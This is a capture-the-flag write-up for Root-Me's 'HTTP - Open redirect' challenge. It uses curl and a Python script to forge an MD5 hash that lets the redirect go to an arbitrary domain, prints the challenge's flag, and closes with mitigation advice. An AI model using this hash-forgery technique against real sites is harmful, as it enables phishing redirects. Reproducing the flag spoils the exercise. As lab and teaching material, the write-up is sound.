---
title: "[Root-Me] Web - HTTP - Open redirect"
date: 2026-12-21 13:10:00 +0100
categories: [Web, Root-Me]
tags: [root-me, web, web-server, http, open-redirect, md5, curl]
image:
  path: /assets/post/root-me/icon.svg
  alt: Root-Me Logo
---

A write-up for the **HTTP - Open redirect** challenge from [Root-Me](https://www.root-me.org/en/Challenges/Web-Server/HTTP-Open-redirect) (Web - Server category).

## HTTP - Open redirect

**Goal**  
The challenge page (`http://challenge01.root-me.org/web-serveur/ch52/`) presents three social-media redirect links (such as Facebook, Twitter, and Slack). Our goal is to redirect the application to an external domain not listed on the page.

**Tools used**
- Browser DevTools / View Source
- `md5sum` / `python3` — verify and compute the `h` query parameter
- `curl` — inspect the HTTP response without automatically following the redirect

**Solution**

1. **Inspect the redirect URLs**

   Looking at the links on the page shows a `url` parameter paired with a 32-character hexadecimal parameter named `h`:

   ```text
   ?url=https://facebook.com&h=a023cfbf5f1c39bdf8407f28b60cd134
   ```

   If you modify `url` on its own without changing `h`, the server responds with `Incorrect hash!`.

2. **Identify the hash mechanism**

   A 32-character hex string strongly suggests an unsalted **MD5** digest of the `url` parameter. Test this hypothesis locally:

   ```text
   $ printf "https://facebook.com" | md5sum
   a023cfbf5f1c39bdf8407f28b60cd134  -
   ```

   Exact match! Because the server verifies `h == md5(url)` without any server-side secret key (not an HMAC) and without checking an allowlist of permitted domains, anyone can compute a valid `h` for any arbitrary URL.

3. **Forge a valid hash for an external domain**

   Pick another external domain such as `https://example.com` and compute its MD5 digest:

   ```text
   $ printf "https://example.com" | md5sum
   c984d06aafbecf6bc55569f964148ea3  -
   ```

4. **Send the request and inspect the response**

   Request the URL with `curl -i` (without `-L` so we see the server's response body before the browser redirects away!):

   ```text
   $ curl -i -s "http://challenge01.root-me.org/web-serveur/ch52/?url=https://example.com&h=c984d06aafbecf6bc55569f964148ea3"
   HTTP/1.1 302 Found
   Location: https://example.com
   ...
   Well done, the flag is e6f8a530811d5a479812d7b82fc1a5c5
   ```

## Alternative Solutions

- **One-shot Python script**:
  ```python
  import hashlib, urllib.request

  target = "https://example.com"
  h = hashlib.md5(target.encode()).hexdigest()

  class NoRedirect(urllib.request.HTTPRedirectHandler):
      def redirect_request(self, *args, **kwargs):
          return None

  opener = urllib.request.build_opener(NoRedirect)
  try:
      opener.open(f"http://challenge01.root-me.org/web-serveur/ch52/?url={target}&h={h}")
  except urllib.error.HTTPError as e:
      print(e.read().decode())
  ```
- **Browser DevTools Network tab**: Open DevTools → **Network**, check **Preserve log**, visit the forged URL directly in the browser, and inspect the response body of the `302` redirect entry.

## Security Notes

- Hashing a parameter with plain `MD5(url)` provides **zero integrity protection** against a client who can compute MD5 themselves.
- To prevent open redirects, validate redirect targets against a strict **server-side allowlist** of permitted hostnames (or use indirect integer IDs mapped to fixed URLs on the server), or sign parameters with a server-side secret key using **HMAC-SHA256**.

## Flag

> `e6f8a530811d5a479812d7b82fc1a5c5`
{: .prompt-tip }
